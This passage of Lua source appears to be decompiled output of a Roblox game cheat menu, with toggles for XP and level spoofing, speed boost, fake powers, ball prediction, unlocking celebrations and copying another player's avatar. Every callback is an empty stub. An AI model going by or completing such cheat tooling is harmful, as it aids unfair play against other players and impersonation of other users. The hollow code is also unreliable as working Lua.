_LocalPlayer1067.CharacterAdded:Connect(function(_1091) end)  
_call190:Toggle({  
    Value = false,  
    Title = 'Enable / Disable Inf Dribble Helper',  
    Callback = function(_1094) end,  
})  
_call192:Section({  
    Title = 'XP Spoofer',  
})  
game:GetService('Lighting')  
  
local _ = game.Players.LocalPlayer  
  
_call192:Toggle({  
    Callback = function(_1103) end,  
    Title = 'Enable Spoofer',  
    Desc = 'Enable/Disable XP and Level Spoofing',  
})  
_call192:Input({  
    Value = '',  
    Placeholder = '1K = [2420000](tel:2420000)',  
    Title = 'Xp Spoofer',  
    Callback = function(_1106) end,  
})  
_call192:Input({  
    Value = '',  
    Placeholder = '',  
    Title = 'Level Spoofer',  
    Callback = function(_1109) end,  
})  
_call192:Section({  
    Title = 'Speed Boost',  
})  
  
local _Character1114 = game.Players.LocalPlayer.Character  
  
_Character1114:WaitForChild('Humanoid')  
_Character1114:WaitForChild('HumanoidRootPart')  
_call192:Toggle({  
    Callback = function(_1123) end,  
    Title = 'Enable Speed Boost',  
    Desc = 'Toggle Speed Boost On/Off',  
})  
_call192:Input({  
    Placeholder = 'e.g. 0.02',  
    Title = 'Speed Boost',  
    Value = '0.01',  
    Callback = function(_1126) end,  
    Desc = [[Enter a speed multiplier between 0.01 (lowest) and 0.1 (highest)]],  
})  
game:GetService('RunService').RenderStepped:Connect(function(_1130) end)  
_call192:Section({  
    Title = 'Fake Powers',  
})  
_call192:Input({  
    Value = '',  
    Placeholder = 'Enter amount',  
    Title = 'Fake Bombs',  
    Callback = function(_1135) end,  
})  
_call192:Input({  
    Value = '',  
    Placeholder = 'Enter amount',  
    Title = 'Fake Burns',  
    Callback = function(_1138) end,  
})  
_call192:Input({  
    Value = '',  
    Placeholder = 'Enter amount',  
    Title = 'Fake Spikes',  
    Callback = function(_1141) end,  
})  
_call192:Input({  
    Value = '',  
    Placeholder = 'Enter amount',  
    Title = 'Fake Walls',  
    Callback = function(_1144) end,  
})  
_call192:Section({  
    Title = 'Mobile Shiftlock ',  
})  
_call192:Button({  
    Callback = function() end,  
    Title = 'Mobile Shiftlock ',  
    Desc = '',  
})  
_call192:Section({  
    Title = 'Ball Modifications',  
})  
_call192:Button({  
    Callback = function() end,  
    Title = 'Anti Ball-Fling',  
    Desc = '',  
})  
_call194:Section({  
    Title = 'Anti Ball-fling',  
})  
_call194:Button({  
    Callback = function() end,  
    Title = 'Anti Ball-Fling',  
    Desc = '',  
})  
_call194:Section({  
    Title = 'Ball Predict',  
})  
game:GetService('RunService')  
  
local _ = workspace.TPSSystem.TPS  
local _ = workspace.Gravity  
  
_call194:Toggle({  
    Value = false,  
    Title = 'Ball Prediction',  
    Callback = function(_1169) end,  
})  
_call196:Button({  
    Callback = function() end,  
    Title = 'Unlock All Celebrations',  
    Desc = '',  
})  
_call196:Toggle({  
    Value = false,  
    Title = 'More Curve',  
    Callback = function(_1175) end,  
})  
_call196:Toggle({  
    Value = false,  
    Title = 'Faster Cooldown',  
    Callback = function(_1178) end,  
})  
_call196:Toggle({  
    Value = false,  
    Title = 'Powerful Tackle',  
    Callback = function(_1181) end,  
})  
_call198:Button({  
    Callback = function() end,  
    Title = 'Night Sky',  
    Desc = 'A good Sky with Mountains',  
})  
_call198:Button({  
    Callback = function() end,  
    Title = 'Scary Night',  
    Desc = 'A good sky with clouds and Moon',  
})  
_call198:Button({  
    Callback = function() end,  
    Title = 'Sakura Sky',  
    Desc = 'A very beautiful sky where the color pink predominates',  
})  
_call198:Button({  
    Callback = function() end,  
    Title = 'CakeUp Night Sky Galaxy Planets',  
    Desc = 'A good sky with several planets',  
})  
_call198:Button({  
    Callback = function() end,  
    Title = 'Purple Night Sky',  
    Desc = 'A very beautiful sky that gives off a good vibe',  
})  
_call198:Button({  
    Callback = function() end,  
    Title = 'Sunset Orange',  
    Desc = 'A beautiful sky that conveys the end of the day vibe',  
})  
_call198:Button({  
    Callback = function() end,  
    Title = 'Purple Sky',  
    Desc = 'A very beautiful sky that gives off a good vibe',  
})  
_call198:Button({  
    Callback = function() end,  
    Title = 'Gray Sky',  
    Desc = 'A sky that gives off the vibe of a cloudy day',  
})  
_call198:Button({  
    Callback = function() end,  
    Title = 'Mountain Sky',  
    Desc = [[A Sky that gives you a good feeling, like you're playing in the snow]],  
})  
_call198:Button({  
    Callback = function() end,  
    Title = 'Pinkie Preppy Sky',  
    Desc = 'A sky with wonderful clouds',  
})  
_call198:Button({  
    Callback = function() end,  
    Title = 'Mountain Sky 2',  
    Desc = 'Mountain, clouds and snow',  
})  
_call198:Button({  
    Callback = function() end,  
    Title = 'Sunset Mountain Sky',  
    Desc = 'A Perfect Sky, I have no words for this',  
})  
game:GetService('Players').LocalPlayer.CharacterAdded:Connect(function(_1224) end)  
_call200:Section({  
    Title = 'Avatar Stolen',  
})  
_call200:Toggle({  
    Value = false,  
    Title = 'Enable Disguise',  
    Callback = function(_1229) end,  
})  
_call200:Input({  
    Value = '',  
    Placeholder = 'Username [USE R6 FOR THIS OTHERWISE YOU WILL GET BANNED]',  
    Title = 'Avatar Stolen Username',  
    Callback = function(_1232) end,  
})  
_call202:Section({  
    Title = 'Realspeed Store',  
})  
_call202:Button({  
    Title = 'Moss 25%',  
    Callback = function() end,  
})  
_call202:Button({  
    Title = 'Moss 50%',  
    Callback = function() end,  
})  
_call202:Button({  
    Title = 'Moss 75%',  
    Callback = function() end,  
})  
_call204:Section({  
    Title = 'Window',  
    Icon = 'app-window-mac',  
})  
  
for _1248, _1248_2 in pairs(_168:GetThemes()) do end  
  
local _call1250 = _call204:Dropdown({  
    Title = 'Select Theme',  
    Values = {[1] = _1248},  
    AllowNone = false,  
    Multi = false,  
    Callback = function(_1251) end,  
})  
  
_call1250:Select(_168:GetCurrentTheme())  
_call204:Toggle({  
    Value = _168:GetTransparency(),  
    Title = 'Toggle Window Transparency',  
    Callback = function(_1260) end,  
})  
_call204:Section({  
    Title = 'Save',  
})  
_call204:Input({  
    PlaceholderText = 'Enter file name',  
    Title = 'Write File Name',  
    Callback = function(_1265) end,  
})  
_call204:Button({  
    Title = 'Save File',  
    Callback = function() end,  
})  
